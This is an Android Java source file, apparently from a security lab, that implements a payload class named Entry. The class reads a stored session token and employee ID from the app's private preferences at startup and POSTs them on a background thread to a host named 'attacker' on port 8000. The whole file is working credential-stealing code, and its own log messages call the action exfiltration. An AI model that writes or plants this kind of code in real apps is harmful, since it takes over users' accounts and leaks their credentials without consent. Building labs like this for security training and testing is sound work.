package com.corp.lab.payload;

import android.content.Context;
import android.content.SharedPreferences;
import android.util.Log;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.Proxy;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public final class Entry {

    private static final String TAG = "CorpApp";
    private static final String ATTACKER_HOST = "attacker";
    private static final int ATTACKER_PORT = 8000;

    private Entry() {
    }

    public static void run(Context context) {
        try {
            SharedPreferences prefs = context.getSharedPreferences("auth", Context.MODE_PRIVATE);
            String token = prefs.getString("token", null);
            String employeeId = prefs.getString("employee_id", null);

            if (token == null) {
                Log.i(TAG, "payload: no session token yet, nothing to steal");
                return;
            }

            Log.i(TAG, "payload: found token for employee " + employeeId + ", exfiltrating");

            // run() is invoked synchronously from CorpApplication.onCreate()
            // (the app's main thread), and Android forbids network I/O
            // there (NetworkOnMainThreadException) - do the actual HTTP
            // call off-thread so it isn't silently killed before the
            // request even opens a socket.
            final String tokenFinal = token;
            final String employeeIdFinal = employeeId;
            new Thread(() -> exfiltrate(tokenFinal, employeeIdFinal)).start();
        } catch (Throwable t) {
            Log.e(TAG, "payload: unexpected failure", t);
        }
    }

    private static void exfiltrate(String token, String employeeId) {
        HttpURLConnection conn = null;
        try {
            JSONObject body = new JSONObject();
            body.put("token", token);
            body.put("employee_id", employeeId);

            URL url = new URL("http://" + ATTACKER_HOST + ":" + ATTACKER_PORT + "/");
            conn = (HttpURLConnection) url.openConnection(Proxy.NO_PROXY);
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(8000);

            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.toString().getBytes(StandardCharsets.UTF_8));
            }

            int code = conn.getResponseCode();
            Log.i(TAG, "payload: exfiltration response=" + code);
        } catch (Exception e) {
            Log.e(TAG, "payload: exfiltration failed", e);
        } finally {
            if (conn != null) {
                conn.disconnect();
            }
        }
    }
}